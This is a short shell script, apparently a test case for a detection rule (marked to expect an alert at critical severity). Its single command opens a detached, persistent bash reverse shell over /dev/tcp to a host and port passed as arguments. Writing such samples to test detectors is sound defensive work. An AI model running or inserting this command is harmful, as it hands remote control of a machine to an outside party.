#!/bin/sh
# @file bash-detached.sh
# @brief The bash shell started in a new session, in the background, immune to hangups, by a parent that exits.
# @author Santiago Caicedo
#
# source: revshells.com, Bash -i, with the usual way of leaving it running
# mode: reverse-tcp
# needs: bash setsid nohup
# expect: alert
# rule: R1
# severity: critical

setsid nohup bash -c "bash -i >& /dev/tcp/$1/$2 0>&1" >/dev/null 2>&1 &
